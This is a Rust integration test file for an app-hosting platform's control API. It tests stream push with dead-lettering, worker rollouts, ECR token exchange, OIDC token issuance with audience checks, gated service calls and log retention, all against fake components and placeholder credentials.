    let dep = svc["environments"][0]["latest"]["id"].as_str().unwrap();
    let d = settled(&w, id, "production", dep).await;
    assert_eq!(d["status"], "failed", "{d}");
    let url = format!("/v1/apps/services/{id}/environments/production/deploys/{dep}/explain");
    let (st, e) = call(&w.api, "POST", &url, None).await;
    assert_eq!(st, StatusCode::CONFLICT, "no model on this server: {e}");
    let model = Arc::new(FakeModel::default());
    w.apps.set_explainer(model.clone());
    let (st, e) = call(&w.api, "POST", &url, None).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    assert_eq!((e["summary"].as_str(), e["steps"].as_array().map(Vec::len), e["confidence"].as_str(), e["model"].as_str()), (Some("It never passed its health check."), Some(2), Some("low"), Some("claude-test")), "{e}");
    assert!(e.get("extra").is_none(), "{e}");
    {
        let asked = model.0.lock();
        let (repo, case) = &asked[0];
        assert_eq!(repo, "acme/site");
        assert!(case.contains(d["error"].as_str().unwrap()) && case.contains("# Plan") && case.contains("provider: node"), "{case}");
    }
    // Kept: asking again reads it back, until `again`.
    assert_eq!(call(&w.api, "POST", &url, None).await.1, e);
    assert_eq!(model.0.lock().len(), 1);
    // Asked anew at most once a minute (each answer is charged to the repo's owner).
    assert_eq!(call(&w.api, "POST", &format!("{url}?again=1"), None).await.0, StatusCode::CONFLICT);
    assert_eq!(model.0.lock().len(), 1);
    // A deployment that didn't fail isn't explained.
    let (img, live) = image_service(&w, "api", json!({"port": 80})).await;
    let url = format!("/v1/apps/services/{}/environments/production/deploys/{}/explain", img["id"].as_str().unwrap(), live["id"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &url, None).await.0, StatusCode::CONFLICT);
}

/// A roll stream in memory: what `run.push` reads, commits and dead-letters.
#[derive(Default)]
struct FakeStream {
    records: Mutex<Vec<(String, apps_control::integrations::StreamRecord)>>,
    /// (topic, partition) → the next offset to deliver.
    committed: Mutex<std::collections::HashMap<(String, i32), i64>>,
    produced: Mutex<Vec<(String, apps_control::integrations::StreamRecord)>>,
    /// (topic, partition) → the consumer that holds it, as the broker leases partitions.
    held: Mutex<std::collections::HashMap<(String, i32), String>>,
}

#[async_trait]
impl apps_control::integrations::Resources for FakeStream {
    async fn link_vars(&self, kind: apps_control::model::LinkKind, _ref: &str) -> anyhow::Result<Vec<(String, String)>> {
        anyhow::bail!("no {}", kind.as_str())
    }
    async fn read_group(&self, stream: &str, topic: &str, _group: &str, consumer: &str, _wait_ms: u64, limit: usize) -> anyhow::Result<Vec<apps_control::integrations::StreamRecord>> {
        anyhow::ensure!(stream == "st_ag2345678abc", "no stream {stream}");
        let next: Vec<_> = {
            let committed = self.committed.lock();
            let records = self.records.lock();
            let mut held = self.held.lock();
            let mine = |p: i32, held: &mut std::collections::HashMap<(String, i32), String>| held.entry((topic.to_string(), p)).or_insert_with(|| consumer.to_string()) == consumer;
            records.iter().filter(|(t, r)| t == topic && r.offset >= committed.get(&(t.clone(), r.partition)).copied().unwrap_or(0) && mine(r.partition, &mut held)).take(limit).map(|(_, r)| r.clone()).collect()
        };
        if next.is_empty() {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        Ok(next)
    }
    async fn commit(&self, _stream: &str, topic: &str, _group: &str, _consumer: &str, partition: i32, offset: i64) -> anyhow::Result<()> {
        self.committed.lock().insert((topic.to_string(), partition), offset);
        Ok(())
    }
    async fn produce(&self, _stream: &str, topic: &str, record: &apps_control::integrations::StreamRecord) -> anyhow::Result<()> {
        self.produced.lock().push((topic.to_string(), record.clone()));
        Ok(())
    }
    async fn leave(&self, _stream: &str, _group: &str, consumer: &str) -> anyhow::Result<()> {
        self.held.lock().retain(|_, c| c != consumer);
        Ok(())
    }
    async fn backlog(&self, _stream: &str, _group: &str) -> anyhow::Result<u64> {
        let committed = self.committed.lock();
        Ok(self.records.lock().iter().filter(|(t, r)| r.offset >= committed.get(&(t.clone(), r.partition)).copied().unwrap_or(0)).count() as u64)
    }
}

/// `run.push` (Cloud Run's Pub/Sub push): a stream's records are POSTed to a web service's path
/// and the group's offset moves on each 2xx; a record its path keeps refusing goes to the
/// dead-letter topic after `max_attempts`; nothing is read from a stream that isn't on the
/// service's project; and push is a web service's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_stream_is_pushed_to_a_web_service() {
    let stream = Arc::new(FakeStream::default());
    let rec = |offset: i64, value: &str| apps_control::integrations::StreamRecord { partition: 0, offset, timestamp: 1, key: None, value: Some(value.as_bytes().to_vec()), headers: vec![] };
    stream.records.lock().extend([("orders".to_string(), rec(0, "a")), ("orders".to_string(), rec(1, "b")), ("poison".to_string(), rec(0, "x")), ("shared".to_string(), rec(0, "c"))]);
    let s2 = stream.clone();
    let w = world_full(|_| {}, false, move |d| {
        d.resources = s2;
        d.secrets = Arc::new(FakeIssuer::default());
    })
    .await;
    // `auth: "oidc"` (Pub/Sub push's and Cloud Scheduler's OIDC tokens), on a push and a path
    // schedule: the bearer is roll's token for the service, instead of `CRON_SECRET`.
    let push = json!([
        {"stream": "st_ag2345678abc", "topic": "orders", "group": "web", "path": "/events", "auth": "oidc"},
        {"stream": "st_ag2345678abc", "topic": "poison", "group": "web", "path": "/bad/x", "dead_letter": "dead", "max_attempts": 2},
        {"stream": "st_ag2345678abc", "topic": "shared", "group": "web", "path": "/legacy"}
    ]);
    let schedules = json!([{"name": "tick", "schedule": "*/5 * * * *", "path": "/api/cron", "auth": "oidc"}]);
    let body = json!({ "project": w.project, "name": "web", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "push": push, "schedules": schedules}, "variables": {"FAKE_MISSING": "/bad", "FAKE_LOG_AUTH": "1", "CRON_SECRET": "shared-secret"} });
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(body)).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await["status"], "active");
    // Not on its project: off, and said why (the push loop says so a moment later: waited for).
    let now = code_sql::now_ms();
    w.apps.cron_pass(now).await;
    let logs = format!("/v1/apps/services/{id}/environments/production/logs");
    let said = |l: &Value| l.as_array().is_some_and(|a| a.iter().any(|l| l["text"].as_str().is_some_and(|t| t.contains("isn't on this service's project"))));
    let log = get_until(&w.api, &logs, said).await;
    assert!(said(&log), "{log}");
    assert!(stream.committed.lock().is_empty());
    let ws = w.apps.deps.workspace.clone().unwrap();
    ws.place(roll_workspace::Scope::All, &w.project, roll_workspace::Kind::Stream, "st_ag2345678abc", 0.0, 0.0).unwrap();
    let token = format!("jwt.roll-apps:{}:{id}:production.{}", w.project, svc["environments"][0]["url"].as_str().unwrap());
    let want = [format!("bearer /events {token}"), "bearer /legacy shared-secret".to_string(), format!("bearer /api/cron {token}")];
    let bearers = || async {
        let (_, log) = call(&w.api, "GET", &logs, None).await;
        log.as_array().unwrap().iter().filter_map(|l| l["text"].as_str().map(str::to_string)).filter(|t| t.starts_with("bearer ")).collect::<Vec<_>>()
    };
    let done = || {
        let c = stream.committed.lock();
        c.get(&("orders".into(), 0)) == Some(&2) && c.get(&("poison".into(), 0)) == Some(&1) && c.get(&("shared".into(), 0)) == Some(&1)
    };
    let mut lines = Vec::new();
    for i in 0..200 {
        w.apps.cron_pass(now + (i + 6) * 60_000).await;
        lines = bearers().await;
        if done() && want.iter().all(|w| lines.contains(w)) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(done(), "{:?}", stream.committed.lock());
    assert!(want.iter().all(|w| lines.contains(w)), "{lines:?}");
    // What the app got: each record as a CloudEvent, the refused one tried twice.
    let (_, log) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs"), None).await;
    let got: Vec<&str> = log.as_array().unwrap().iter().filter_map(|l| l["text"].as_str()).filter(|t| t.starts_with("got event")).collect();
    for want in ["got event orders/0/0 (try 1, sh.roll.stream.record)", "got event orders/0/1 (try 1, ", "got event poison/0/0 (try 2, "] {
        assert!(got.iter().any(|g| g.starts_with(want)), "{want}: {got:?}");
    }
    assert_eq!(got.iter().filter(|g| g.starts_with("got event orders/0/0 ")).count(), 1, "several loops a rule, never one record twice: {got:?}");
    // As they stand: nothing behind, what went where.
    let (_, states) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/push"), None).await;
    let by = |t: &str| states.as_array().unwrap().iter().find(|s| s["topic"] == t).cloned().unwrap_or_else(|| panic!("{states}"));
    assert_eq!((by("orders")["delivered"].as_u64(), by("orders")["lag"].as_u64(), by("poison")["dead_lettered"].as_u64()), (Some(2), Some(0), Some(1)), "{states}");
    let produced = stream.produced.lock().clone();
    assert_eq!(produced.len(), 1, "{produced:?}");
    let (topic, dead) = &produced[0];
    assert_eq!((topic.as_str(), dead.value.as_deref()), ("dead", Some(&b"x"[..])));
    assert!(dead.headers.iter().any(|(k, v)| k == "x-roll-error" && String::from_utf8_lossy(v).contains("answered 404 after 2 tries")), "{dead:?}");
    // Push is a web service's.
    let worker = json!({ "project": w.project, "name": "jobs", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"type": "worker", "push": [push[1].clone()]} });
    assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(worker)).await.0, StatusCode::BAD_REQUEST);
    // An auth that isn't oidc, or oidc on a command, is refused.
    let bad = json!({"run": {"schedules": [{"name": "c", "schedule": "@daily", "command": "x", "auth": "oidc"}]}});
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(bad)).await.0, StatusCode::BAD_REQUEST);
    let bad = json!({"run": {"push": [{"stream": "st_ag2345678abc", "topic": "orders", "group": "web", "path": "/events", "auth": "basic"}]}});
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(bad)).await.0, StatusCode::BAD_REQUEST);
}

/// A worker that must run alone (`rollout.overlap: false`, Fly's `immediate`, Heroku's workers):
/// a deploy stops the old instance before the new one starts, so two never run at once (with
/// overlap, the default, they do for a moment); without overlap there are no gradual steps.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_worker_without_overlap_never_runs_twice() {
    let w = world().await;
    let peak_of = |run: Value| {
        let w = &w;
        async move {
            let (svc, d1) = image_service(w, if run["rollout"]["overlap"] == false { "alone" } else { "pair" }, run).await;
            assert_eq!(d1["status"], "active", "{d1}");
            let id = svc["id"].as_str().unwrap().to_string();
            let (fake, sid, stop) = (w.fake.clone(), id.clone(), Arc::new(std::sync::atomic::AtomicBool::new(false)));
            let stop2 = stop.clone();
            let sampler = tokio::spawn(async move {
                let mut peak = 0;
                while !stop2.load(Ordering::SeqCst) {
                    peak = peak.max(fake.instances(&sid).iter().filter(|(_, _, st)| *st == FakeState::Running).count());
                    tokio::time::sleep(Duration::from_millis(1)).await;
                }
                peak
            });
            let (_, d2) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
            assert_eq!(settled(w, &id, "production", d2["id"].as_str().unwrap()).await["status"], "active");
            stop.store(true, Ordering::SeqCst);
            (id, sampler.await.unwrap())
        }
    };
    let (id, alone) = peak_of(json!({"type": "worker", "min_instances": 1, "rollout": {"overlap": false}})).await;
    assert_eq!(alone, 1, "never two at once");
    let (_, svc) = call(&w.api, "GET", &format!("/v1/apps/services/{id}"), None).await;
    assert_eq!(svc["run"]["rollout"]["overlap"], false, "{svc}");
    let (_, pair) = peak_of(json!({"type": "worker", "min_instances": 1})).await;
    assert_eq!(pair, 2, "the default overlaps");
    let steps = json!({ "project": w.project, "name": "web", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "rollout": {"overlap": false, "steps": [10]}} });
    assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(steps)).await.0, StatusCode::BAD_REQUEST);
}

/// A private ECR image (Render's ECR credentials, Cloud Run's Artifact Registry): the service's
/// access key, sealed, is exchanged at a pull for ECR's token (user `AWS`), kept until it nears
/// its expiry; a key for another registry or region is refused.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_ecr_image_pulls_with_a_token_from_its_access_key() {
    use base64::Engine;
    // ECR's GetAuthorizationToken, as the AWS SDK asks it: what was asked is kept.
    let asked: Arc<Mutex<Vec<String>>> = Arc::default();
    let a2 = asked.clone();
    let ecr = axum::Router::new().fallback(move |headers: axum::http::HeaderMap| {
        let asked = a2.clone();
        async move {
            let target = headers.get("x-amz-target").and_then(|v| v.to_str().ok()).unwrap_or("").to_string();
            let auth = headers.get("authorization").and_then(|v| v.to_str().ok()).unwrap_or("").to_string();
            asked.lock().push(format!("{target} {auth}"));
            let token = base64::engine::general_purpose::STANDARD.encode("AWS:ecr-token-1");
            let expires = (code_sql::now_ms() / 1000 + 12 * 3600) as f64;
            ([("content-type", "application/x-amz-json-1.1")], json!({ "authorizationData": [{ "authorizationToken": token, "expiresAt": expires, "proxyEndpoint": "https://123456789012.dkr.ecr.eu-west-1.amazonaws.com" }] }).to_string())
        }
    });
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let endpoint = format!("http://{}", l.local_addr().unwrap());
    tokio::spawn(async move { axum::serve(l, ecr).await.unwrap() });
    let w = world_with(move |c| c.ecr_endpoint = Some(endpoint)).await;
    let image = "123456789012.dkr.ecr.eu-west-1.amazonaws.com/api:1";
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "api", "source": {"kind": "image", "image": image}, "run": {"port": 80} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let reg = format!("/v1/apps/services/{id}/registry");
    let key = json!({"kind": "ecr", "access_key_id": "AKIAEXAMPLEKEY12345", "secret_access_key": "ecr-secret-key"});
    let (st, s) = call(&w.api, "PUT", &reg, Some(key.clone())).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    assert_eq!(s["registry"], json!({"server": "123456789012.dkr.ecr.eu-west-1.amazonaws.com", "username": "AKIAEXAMPLEKEY12345", "kind": "ecr", "region": "eu-west-1"}));
    assert!(!s.to_string().contains("ecr-secret-key"));
    {
        let asked = asked.lock();
        assert!(asked[0].starts_with("AmazonEC2ContainerRegistry_V20150921.GetAuthorizationToken AWS4-HMAC-SHA256 Credential=AKIAEXAMPLEKEY12345/") && asked[0].contains("/eu-west-1/ecr/"), "{asked:?}");
    }
    // A deploy pulls as ECR's user, with the token kept (no second exchange).
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", d["id"].as_str().unwrap()).await["status"], "active");
    assert_eq!(w.fake.pulled_as.lock().as_deref(), Some("AWS"));
    assert_eq!(asked.lock().len(), 1, "the token is kept until it nears its expiry");
    let raw = std::fs::read(w.apps.cfg.home.join("apps.db")).unwrap();
    assert!(!raw.windows(14).any(|x| x == b"ecr-secret-key"));
    // Another region than the registry's, or an image that isn't on ECR, is refused.
    let mut other = key.clone();
    other["region"] = json!("us-east-1");
    assert_eq!(call(&w.api, "PUT", &reg, Some(other)).await.0, StatusCode::BAD_REQUEST);
    let (_, hub) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "hub", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80} }))).await;
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{}/registry", hub["id"].as_str().unwrap()), Some(key)).await.0, StatusCode::BAD_REQUEST);
}

/// roll's issuer as rolld lends it: a token naming the instance's subject and audience, counted;
/// none for a service its project doesn't stand for.
#[derive(Default)]
struct FakeIssuer(std::sync::atomic::AtomicUsize);

#[async_trait]
impl apps_control::integrations::SecretSource for FakeIssuer {
    fn name(&self) -> &'static str {
        "fake issuer"
    }
    async fn resolve(&self, _project: &str, _env: &str, _service: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
        Ok(Vec::new())
    }
    async fn issue(&self, project: &str, service: &str, env: &str, aud: &str, _ttl: Duration) -> anyhow::Result<Option<String>> {
        anyhow::ensure!(!service.is_empty() && project.starts_with("prj"), "project {project} doesn't stand for {service}");
        self.0.fetch_add(1, Ordering::SeqCst);
        Ok(Some(format!("jwt.roll-apps:{project}:{service}:{env}.{aud}")))
    }
    async fn verify_issued(&self, token: &str, aud: &str) -> Option<String> {
        let (sub, for_aud) = token.strip_prefix("jwt.")?.split_once('.')?;
        (for_aud == aud).then(|| sub.to_string())
    }
}

/// Another service of the project calls a gated one (`access.callers`; Cloud Run's invoker): with
/// roll's token for this environment as `x-roll-caller`, the services it names get in and the app
/// is told which; another service, another environment, a token for another audience, or none
/// stays out.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn another_service_calls_a_gated_one_with_rolls_token() {
    let issuer = Arc::new(FakeIssuer::default());
    let i2 = issuer.clone();
    let w = world_full(|_| {}, false, move |d| d.secrets = i2).await;
    let (api, _) = image_service(&w, "api", json!({"port": 80})).await;
    let (web, _) = image_service(&w, "web", json!({"port": 80})).await;
    let (other, _) = image_service(&w, "other", json!({"port": 80})).await;
    let (api, web, other) = (api["id"].as_str().unwrap().to_string(), web["id"].as_str().unwrap().to_string(), other["id"].as_str().unwrap().to_string());
    let base = format!("/v1/apps/services/{api}/environments/production");
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"access": {"callers": ["web"]}}))).await;
    assert_eq!((st, &e["callers"]), (StatusCode::OK, &json!(["web"])), "{e}");
    let h = host(&e["url"]);
    let aud = format!("roll-apps:{api}/production");
    let token = |svc: &str, env: &str, aud: &str| format!("jwt.roll-apps:{}:{svc}:{env}.{aud}", w.project);
    let ask = |t: Option<String>| {
        let (public, h) = (w.public.clone(), h.clone());
        async move {
            let mut r = Request::get("/orders").header("host", h.as_str());
            if let Some(t) = t {
                r = r.header("x-roll-caller", t);
            }
            let resp = public.oneshot(r.body(Body::empty()).unwrap()).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let (st, seen) = ask(Some(token(&web, "production", &aud))).await;
    assert_eq!((st, seen["visitor"].as_str()), (StatusCode::OK, Some(format!("roll-apps:{}:{web}:production", w.project).as_str())), "{seen}");
    assert_eq!(ask(Some(token(&other, "production", &aud))).await.0, StatusCode::UNAUTHORIZED, "a service it doesn't name");
    assert_eq!(ask(Some(token(&web, "production", "roll-apps:svc_else/production"))).await.0, StatusCode::UNAUTHORIZED, "a token for another environment");
    assert_eq!(ask(None).await.0, StatusCode::UNAUTHORIZED, "nobody else");
    call(&w.api, "PUT", &base, Some(json!({"access": {"callers": ["web/staging"]}}))).await;
    assert_eq!(ask(Some(token(&web, "production", &aud))).await.0, StatusCode::UNAUTHORIZED, "its production isn't its staging");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"access": {"callers": ["Bad Name"]}}))).await.0, StatusCode::BAD_REQUEST);
}

/// Instances' OIDC tokens (Vercel's OIDC federation): with `run.oidc_audiences`, each instance has
/// a sealed `ROLL_OIDC_URL` that answers roll's token for its own subject, for an audience the
/// service names (the first by default; another is a 403), kept until it nears its expiry; a
/// wrong token reads nothing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_instance_reads_its_oidc_token_for_an_allowed_audience() {
    let issuer = Arc::new(FakeIssuer::default());
    let i2 = issuer.clone();
    let w = world_full(|_| {}, false, move |d| d.secrets = i2).await;
    let run = json!({"port": 80, "oidc_audiences": ["sts.amazonaws.com", "roll", "roll-apps-dns", "Roll-Apps-DNS"]});
    let (svc, d) = image_service(&w, "api", run).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_ECHO": "ROLL_OIDC_URL,ROLL_OIDC_AUDIENCE"}}))).await;
    let (_, d2) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let d2 = settled(&w, &id, "production", d2["id"].as_str().unwrap()).await;
    let _ = d;
    let (_, body) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d2["id"].as_str().unwrap()).await;
    let url = body["vars"]["ROLL_OIDC_URL"].as_str().unwrap_or_else(|| panic!("{body}")).to_string();
    assert_eq!(body["vars"]["ROLL_OIDC_AUDIENCE"], "sts.amazonaws.com");
    assert!(!call(&w.api, "GET", &format!("{base}/variables"), None).await.1.to_string().contains(&url), "sealed");
    let path = url.trim_start_matches("http://127.0.0.1:7070").to_string();
    let get = |p: String| {
        let public = w.public.clone();
        async move {
            let resp = public.oneshot(Request::builder().uri(p).body(Body::empty()).unwrap()).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let (st, t) = get(path.clone()).await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(t["token"], format!("jwt.roll-apps:{}:{id}:production.sts.amazonaws.com", w.project), "{t}");
    assert_eq!(get(format!("{path}?aud=roll")).await.1["token"], format!("jwt.roll-apps:{}:{id}:production.roll", w.project));
    assert_eq!(get(path.clone()).await.1["token"], t["token"], "kept");
    assert_eq!(issuer.0.load(Ordering::SeqCst), 2, "one signature an audience");
    assert_eq!(get(format!("{path}?aud=evil.example")).await.0, StatusCode::FORBIDDEN);
    assert_eq!(get(format!("{path}?aud=roll-apps-dns")).await.0, StatusCode::FORBIDDEN, "roll's own audience for a domain's records (Route 53's and Cloud DNS's), even listed");
    assert_eq!(get(format!("{path}?aud=Roll-Apps-DNS")).await.0, StatusCode::FORBIDDEN, "in any case");
    assert_eq!(get(format!("{path}x")).await.0, StatusCode::NOT_FOUND);
    // Its token is apps' own kind, checksummed for scanners; found leaked, the address reads
    // nothing at once and a redeploy hands the instances a new one.
    let secret = path.rsplit('/').next().unwrap().to_string();
    assert!(secret.starts_with("rlr_") && roll_auth::credentials::checksum_ok(&secret), "{secret}");
    assert!(w.apps.revoke_leaked_address(&secret).is_some());
    assert_eq!(get(path.clone()).await.0, StatusCode::NOT_FOUND);
    let mut fresh = String::new();
    for _ in 0..200 {
        let (_, ds) = call(&w.api, "GET", &format!("{base}/deploys"), None).await;
        if let Some(d) = ds.as_array().unwrap().iter().find(|d| d["trigger"] == "rollback" && d["status"] == "active") {
            let (_, b) = visit_deployment(&w, &host(&svc["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
            fresh = b["vars"]["ROLL_OIDC_URL"].as_str().unwrap_or_default().trim_start_matches("http://127.0.0.1:7070").to_string();
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(!fresh.is_empty() && fresh != path, "redeployed with a new address");
    assert_eq!(get(fresh.clone()).await.0, StatusCode::OK);
    // An environment's URL is roll's pushes' and schedules' audience: no instance may ask for it.
    let victim = svc["environments"][0]["url"].as_str().unwrap().to_string();
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"oidc_audiences": ["sts.amazonaws.com", victim]}}))).await;
    assert_eq!(st, StatusCode::OK, "{s}");
    let q: String = url::form_urlencoded::byte_serialize(victim.as_bytes()).collect();
    assert_eq!(get(format!("{fresh}?aud={q}")).await.0, StatusCode::FORBIDDEN);
    // Too many or empty audiences are refused.
    let (_, s2) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"oidc_audiences": ["a", "b", "c", "d", "e", "f"]}}))).await;
    assert!(s2.to_string().contains("oidc_audiences"), "{s2}");
}

/// Logs past an environment's retention go, chunk by chunk (a week by default; 30 or 90 days
/// when it says, never for a preview), its output, access log and Vitals alike; a deleted
/// environment's go with it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn logs_past_their_retention_are_deleted() {
    let w = world_full(|_| {}, true, |_| {}).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let objects = pg_storage::Objects::new(&pg_storage::StorageConfig::Local(w._dir.path().join("objects"))).unwrap();
    let (day, now) = (86_400_000i64, code_sql::now_ms());
    let put = |kind: &str, env: &str, at: i64| {
        let key = format!("apps/logs/{kind}/{id}/{env}/{at:016}-000000.ndjson");
        let line = json!({"t": at, "stream": "stdout", "instance": null, "deployment": null, "text": "x"}).to_string();
        let objects = &objects;
        async move { objects.put(&key, bytes::Bytes::from(line)).await.unwrap() }
    };
    let (old, month, recent) = (now - 10 * day, now - 20 * day, now - day);
    let left = |env: &str| {
        let (objects, prefix) = (&objects, format!("apps/logs/env/{id}/{env}/"));
        // The service's own lines (a chunk of today's) aside.
        let ours = [old, month, recent].map(|t| format!("{t:016}-"));
        async move { objects.list(&prefix).await.unwrap().into_iter().map(|(k, _)| k.rsplit('/').next().unwrap().to_string()).filter(|n| ours.iter().any(|o| n.starts_with(o))).collect::<Vec<_>>() }
    };
    for kind in ["env", "http", "vitals"] {
        put(kind, "production", old).await;
        put(kind, "production", recent).await;
    }
    // Hourly (the node's own pass at its start was the last).
    w.apps.cron_pass(now + 3_600_000).await;
    assert_eq!(left("production").await, vec![format!("{recent:016}-000000.ndjson")], "a week by default");
    assert_eq!(objects.list(&format!("apps/logs/vitals/{id}/production/")).await.unwrap().len(), 1, "Vitals too");
    // Kept 30 days: a 20-day-old chunk stays; 14 isn't a choice.
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"log_retention_days": 14}))).await.0, StatusCode::BAD_REQUEST);
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"log_retention_days": 30}))).await;
    assert_eq!((st, &e["log_retention_days"]), (StatusCode::OK, &json!(30)), "{e}");
    put("env", "production", month).await;
    w.apps.cron_pass(now + 2 * 3_600_000).await;
    assert_eq!(left("production").await.len(), 2, "kept for its 30 days");
    // What's kept past the first week is metered.
    let stored: f64 = w.apps.store.usage(&id, Some("production"), 0).unwrap().iter().map(|(_, u)| u.stored_gb_hours).sum();
    assert!(stored > 0.0, "{stored}");
    // A deleted environment's logs go with it.
    call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/staging"), Some(json!({}))).await;
    put("env", "staging", recent).await;
    // Two deletes at once: one removes it, and one entry says so (the loser's cleanup writes none).
    let staging = format!("/v1/apps/services/{id}/environments/staging");
    let (a, b) = tokio::join!(call(&w.api, "DELETE", &staging, None), call(&w.api, "DELETE", &staging, None));
    assert!(a.0.is_success() || b.0.is_success(), "{a:?} {b:?}");
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert_eq!(trail.as_array().unwrap().iter().filter(|e| e["kind"] == "audit.environment.removed").count(), 1, "{trail}");
    assert!(left("staging").await.is_empty());
}

/// roll secrets as a closed environment sees it: `STRIPE_KEY` bound to `api.stripe.com`, a
/// placeholder in a closed environment and the value elsewhere, an interception for the project
/// environment, and its end (what was asked, kept).
#[derive(Default)]
/// What it was asked, in order, and the CA it answers (a test swaps it: a renewal).
struct FakeVault(Mutex<Vec<String>>, Mutex<String>);

/// Its CA's name answers `covers("ca:<name>")`: which CA a network's proxy serves. It counts the
/// connections it was asked about (`live`) and the leaves it made.
struct FakeInterception(String, std::sync::atomic::AtomicUsize, std::sync::atomic::AtomicUsize);

impl FakeInterception {
    fn new(ca: String) -> FakeInterception {
        FakeInterception(ca, Default::default(), Default::default())
    }
}

impl roll_intercept::Interception for FakeInterception {
    fn live(&self) -> anyhow::Result<bool> {
        self.1.fetch_add(1, Ordering::SeqCst);
        Ok(true)
    }
    fn covers(&self, host: &str) -> bool {
        host == "api.stripe.com" || host.strip_prefix("ca:") == Some(self.0.as_str())
    }
    fn leaf(&self, host: &str) -> anyhow::Result<roll_intercept::Leaf> {
        self.2.fetch_add(1, Ordering::SeqCst);
        let made = rcgen::generate_simple_self_signed(vec![host.to_string()])?;
        Ok(roll_intercept::Leaf { cert_pem: made.cert.pem(), key_pem: made.signing_key.serialize_pem().into() })
    }
    fn filter(&self, _req: roll_intercept::Outgoing<'_>) -> Result<roll_intercept::Filtered, String> {
        Ok(Default::default())
    }
}

#[async_trait]
impl apps_control::integrations::SecretSource for FakeVault {
    fn name(&self) -> &'static str {
        "fake vault"
    }
    async fn resolve(&self, _project: &str, _env: &str, _service: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
        Ok(vec![apps_control::integrations::SecretVar { folder: false, binding: None, name: "STRIPE_KEY".into(), value: "sk_live_real".into(), sensitive: true, link: None, plain: false }])
    }
    /// As roll secrets does: each placeholder made is new random text (and a record), made only
    /// when asked to mint; otherwise a marker with its binding.
    async fn resolve_closed(&self, _project: &str, _env: &str, _service: &str, maker: Option<&str>, mint: bool) -> anyhow::Result<apps_control::integrations::ClosedSecrets> {
        let value = match mint {
            true => {
                self.0.lock().push(format!("closed by {}", maker.unwrap_or("-")));
                let n = self.0.lock().iter().filter(|l| l.starts_with("minted")).count();
                self.0.lock().push(format!("minted {n}"));
                format!("rlph_placeholder{n}")
            }
            false => "rlph_(made at deploy)".to_string(),
        };
        Ok(apps_control::integrations::ClosedSecrets { vars: vec![apps_control::integrations::SecretVar { folder: false, binding: Some("api.stripe.com".into()), name: "STRIPE_KEY".into(), value, sensitive: false, link: None, plain: false }], notice: None })
    }
    async fn intercept(&self, project: &str, env: &str, _hosts: &[String]) -> anyhow::Result<Option<apps_control::integrations::Intercept>> {
        self.0.lock().push(format!("intercept {project}/{env}"));
        let ca = self.1.lock().clone();
